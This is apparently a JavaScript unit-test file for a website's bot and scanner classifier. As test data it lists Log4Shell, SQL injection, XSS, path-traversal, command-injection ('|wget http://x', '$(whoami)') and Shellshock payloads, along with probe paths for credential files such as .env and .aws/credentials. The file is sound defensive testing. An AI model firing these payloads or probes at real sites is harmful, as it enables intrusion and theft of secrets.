import { test } from "node:test";
import assert from "node:assert/strict";
import { classify, normalizePath } from "../src/classify.js";
import { browserHeaders, REAL_BROWSERS } from "./helpers/browsers.js";

const CHROME = REAL_BROWSERS["Chrome on Windows"];
const ask = (pathname, { search = "", headers = browserHeaders(CHROME), cf = {} } = {}) =>
  classify({ pathname, search, headers, cf });
const withUa = (ua, extra = {}) => new Headers({ "user-agent": ua, accept: "*/*", ...extra });

test("scanner paths are caught, whatever the capitalisation or tricks", () => {
  const scanners = [
    "/wp-login.php", "/WP-Login.PHP", "//wp-login.php", "/wp-admin/", "/xmlrpc.php", "/wp-content/plugins/x/readme.txt",
    "/.env", "/.env.production", "/app/.env", "/.git/config", "/.git/HEAD", "/.aws/credentials", "/.DS_Store",
    "/phpmyadmin/", "/pma/", "/adminer.php", "/shell.php", "/index.php", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
    "/backup.zip", "/db.sql", "/site.zip", "/dump.tar.gz", "/error.log", "/id_rsa", "/config.json", "/package.json",
    "/cgi-bin/luci", "/boaform/admin/formLogin", "/actuator/env", "/server-status", "/console", "/jenkins/",
    "/foo;jsessionid=1/wp-admin/", "/admin.aspx", "/login.jsp", "/struts2-showcase/index.action",
  ];
  for (const p of scanners) {
    const v = ask(p);
    assert.equal(v.kind, "scanner", `${p} should be a scanner, got ${v.kind}`);
    assert.ok(v.weight >= 2, `${p} should cost at least 2 strikes`);
  }
});

test("weak signals cost fewer strikes than certain ones", () => {
  assert.equal(ask("/wp-login.php").weight, 3);
  assert.equal(ask("/.env").weight, 3);
  assert.equal(ask("/api/v1/users").weight, 2);
  assert.equal(ask("/admin").weight, 1); // a curious human could type this
  assert.equal(ask("/login").weight, 1);
});

test("decoy kinds match what the scanner is after", () => {
  assert.equal(ask("/.env").decoy, "env");
  assert.equal(ask("/.git/config").decoy, "git");
  assert.equal(ask("/wp-login.php").decoy, "login");
  assert.equal(ask("/phpmyadmin/").decoy, "login");
  assert.equal(ask("/backup.zip").decoy, "notfound");
});

test("attack payloads in the query string are caught", () => {
  const attacks = [
    "?q=${jndi:ldap://evil.example/a}",
    "?id=1 UNION SELECT username,password FROM users",
    "?id=1' OR '1'='1",
    "?s=<script>alert(1)</script>",
    "?file=../../etc/passwd",
    "?cmd=;cat /etc/passwd",
    "?x=$(whoami)",
    "?page=php://filter/convert.base64-encode/resource=index",
    "?a=%00",
  ];
  for (const search of attacks) {
    const v = ask("/", { search });
    assert.equal(v.kind, "scanner", `${search} should be caught`);
    assert.match(v.rule, /^attack:/);
    assert.equal(v.weight, 3);
  }
});

test("a link that a newsletter broke is not an attack, a real command still is", () => {
  for (const search of ["?utm_source=news&amp;id=3", "?page=2&amp;cat=blog", "?a=1&amp;ls=2&amp;nc=3"]) {
    assert.equal(ask("/", { search }).kind, "human", search);
  }
  for (const search of ["?x=1;id", "?cmd=;cat /etc/x", "?u=|wget http://x", "?x=`id`"]) {
    assert.equal(ask("/", { search }).rule, "attack:command-injection", search);
  }
});

test("path traversal and broken encoding are caught", () => {
  assert.equal(ask("/%2e%2e/%2e%2e/etc/passwd").kind, "scanner");
  assert.equal(ask("/..%2f..%2fetc%2fpasswd").kind, "scanner");
  assert.equal(ask("/%252e%252e/secret").kind, "scanner"); // double encoding
  assert.equal(ask("/%").rule, "bad-encoding");
  assert.equal(ask("/%E0%A4%A").rule, "bad-encoding");
});

test("a request header carrying Log4Shell or Shellshock is caught", () => {
  assert.equal(ask("/", { headers: browserHeaders("${jndi:ldap://x/a}") }).kind, "scanner");
  assert.equal(ask("/", { headers: browserHeaders(CHROME, { referer: "() { :; }; /bin/ls" }) }).kind, "scanner");
});

test("the real pages and files of this site are never flagged", () => {
  const legit = [
    "/", "/about/", "/about", "/archive/", "/dalil/", "/hello-world/", "/posts/index.json", "/posts/dalil.md",
    "/style.css", "/app.js", "/theme.js", "/feed.xml", "/sitemap.xml", "/robots.txt", "/favicon.svg", "/favicon.ico",
    "/bots/", "/bots.json", "/.well-known/security.txt", "/.well-known/acme-challenge/abc123", "/apple-touch-icon.png",
  ];
  for (const p of legit) assert.equal(ask(p).kind, "human", `${p} must stay human`);
  // The old-style post links keep working:
  assert.equal(ask("/post.html", { search: "?p=dalil" }).kind, "human");
  assert.equal(ask("/post", { search: "?p=hello-world" }).kind, "human");
});

test("maze entrances are recognised, in any form", () => {
  for (const p of ["/drafts/x", "/drafts/", "/drafts", "/INTERNAL/", "//private//x", "/backup/a/b/c", "/Drafts/%41"]) {
    const v = ask(p);
    assert.equal(v.kind, "maze", `${p} should lead to the maze`);
    assert.equal(v.weight, 1);
  }
});

test("known bad bots, AI crawlers and good bots are recognised by name", () => {
  const bad = ["Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)", "Mozilla/5.0 (compatible; SemrushBot/7~bl; +http://www.semrush.com/bot.html)",
    "Mozilla/5.0 (compatible; MJ12bot/v1.4.8; http://mj12bot.com/)", "Mozilla/5.00 (Nikto/2.1.6)", "sqlmap/1.7#stable (https://sqlmap.org)",
    "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", "Scrapy/2.11.0 (+https://scrapy.org)"];
  for (const ua of bad) assert.equal(ask("/", { headers: withUa(ua) }).kind, "bad_bot", ua);

  const ai = ["Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.1; +https://openai.com/gptbot)",
    "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; ClaudeBot/1.0; +claudebot@anthropic.com)",
    "CCBot/2.0 (https://commoncrawl.org/faq/)", "Mozilla/5.0 (Linux; Android 5.0) AppleWebKit/537.36 (KHTML, like Gecko) Mobile Safari/537.36 (compatible; Bytespider; spider-feedback@bytedance.com)",
    "Mozilla/5.0 (compatible; Amazonbot/0.1; +https://developer.amazon.com/support/amazonbot)", "meta-externalagent/1.1 (+https://developers.facebook.com/docs/sharing/webmasters/crawler)",
    "Mozilla/5.0 (compatible; FacebookBot/1.0; +https://developers.facebook.com/docs/sharing/webmasters/facebookbot/)"];
  for (const ua of ai) assert.equal(ask("/", { headers: withUa(ua) }).kind, "ai_crawler", ua);

  const good = ["Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "Mozilla/5.0 (compatible; Discordbot/2.0; +https://discordapp.com)", "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)",
    "Twitterbot/1.0", "WhatsApp/2.23.20.0 A", "Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)", "Mozilla/5.0 (compatible; UptimeRobot/2.0; http://www.uptimerobot.com/)",
    "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; ChatGPT-User/1.0; +https://openai.com/bot", "Mozilla/5.0 (compatible; DuckDuckBot-Https/1.1; https://duckduckgo.com/duckduckbot)"];
  for (const ua of good) assert.equal(ask("/", { headers: withUa(ua) }).kind, "good_bot", ua);
});

test("link previews and AI training are not confused (facebookexternalhit vs FacebookBot)", () => {
  assert.equal(ask("/", { headers: withUa("facebookexternalhit/1.1") }).kind, "good_bot");
  assert.equal(ask("/", { headers: withUa("FacebookBot/1.0") }).kind, "ai_crawler");
});

test("a faked Googlebot is still caught when it touches a trap", () => {
  const googlebot = withUa("Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)");
  assert.equal(ask("/wp-login.php", { headers: googlebot }).kind, "scanner");
  assert.equal(ask("/drafts/x/", { headers: googlebot }).kind, "maze");
});

test("scripted clients are labelled automation (counted, not blocked)", () => {
  const scripts = ["curl/8.4.0", "python-requests/2.31.0", "Go-http-client/1.1", "okhttp/4.12.0", "Wget/1.21.4", "Java/17.0.8",
    "node-fetch/1.0 (+https://github.com/bitinn/node-fetch)", "PostmanRuntime/7.36.0", "libwww-perl/6.67",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/130.0.0.0 Safari/537.36",
    "SomethingNewBot/1.0 (+https://example.com/bot.html)", ""];
  for (const ua of scripts) {
    const v = ask("/", { headers: withUa(ua) });
    assert.equal(v.kind, "automation", `"${ua}" should look automated`);
  }
});

test("a browser-looking script without the headers a real browser sends is flagged", () => {
  const fake = new Headers({ "user-agent": CHROME, accept: "text/html" }); // no accept-language, no sec-fetch-*
  assert.equal(ask("/", { headers: fake }).kind, "automation");
  // Same UA from a data center, even with a language header, is still suspicious (no sec-fetch + data center).
  const fake2 = new Headers({ "user-agent": CHROME, accept: "*/*", "accept-language": "en" });
  assert.equal(ask("/", { headers: fake2, cf: { asn: 14061 } }).kind, "automation");
  // One weak hint alone is not enough:
  assert.equal(ask("/", { headers: fake2 }).kind, "human");
});

test("real browsers are never flagged, on any page", () => {
  for (const [name, ua] of Object.entries(REAL_BROWSERS)) {
    for (const path of ["/", "/dalil/", "/archive/", "/style.css"]) {
      const v = ask(path, { headers: browserHeaders(ua) });
      assert.equal(v.kind, "human", `${name} on ${path} was flagged as ${v.kind} (${v.rule})`);
    }
  }
});

test("every post slug in posts/index.json classifies as human (the site can never ban its own posts)", async () => {
  const { readFile } = await import("node:fs/promises");
  const posts = JSON.parse(await readFile(new URL("../dailybrief/posts/index.json", import.meta.url), "utf8"));
  for (const p of posts) assert.equal(ask(`/${p.slug}/`).kind, "human", `slug "${p.slug}" looks like a bot target`);
});

test("normalizePath folds the usual disguises into one form", () => {
  assert.equal(normalizePath("//Wp-Login.PHP").path, "/wp-login.php");
  assert.equal(normalizePath("/a/%2E/b").ok, true);
  assert.equal(normalizePath("/foo;bar=1/baz").path, "/foo/baz");
  assert.equal(normalizePath("/a\\b").path, "/a/b");
  assert.equal(normalizePath("").path, "/");
});

test("hostile input cannot make the rules run slowly (ReDoS)", () => {
  const nasty = [
    "a".repeat(5000), " ".repeat(5000) + "union", "union ".repeat(800), "%2e".repeat(1500), "(".repeat(3000),
    "'" + " or ".repeat(1000), "<" + " ".repeat(4000), "${" + "$".repeat(3000), ";" + " ".repeat(3000) + "cat", "/" + "a/".repeat(1000) + ".php",
    "/.env" + "-".repeat(4000),
  ];
  for (const text of nasty) {
    const t0 = performance.now();
    ask("/" + text, { search: "?" + text, headers: browserHeaders(text.slice(0, 300), { referer: text }) });
    const ms = performance.now() - t0;
    assert.ok(ms < 50, `took ${ms.toFixed(1)} ms for input starting ${JSON.stringify(text.slice(0, 20))}`);
  }
});

test("a scanner's User-Agent is cleaned of control characters", () => {
  const v = classify({ pathname: "/", headers: new Headers({ "user-agent": "evil\tbot" }) });
  assert.equal(v.ua, "evil bot");
});
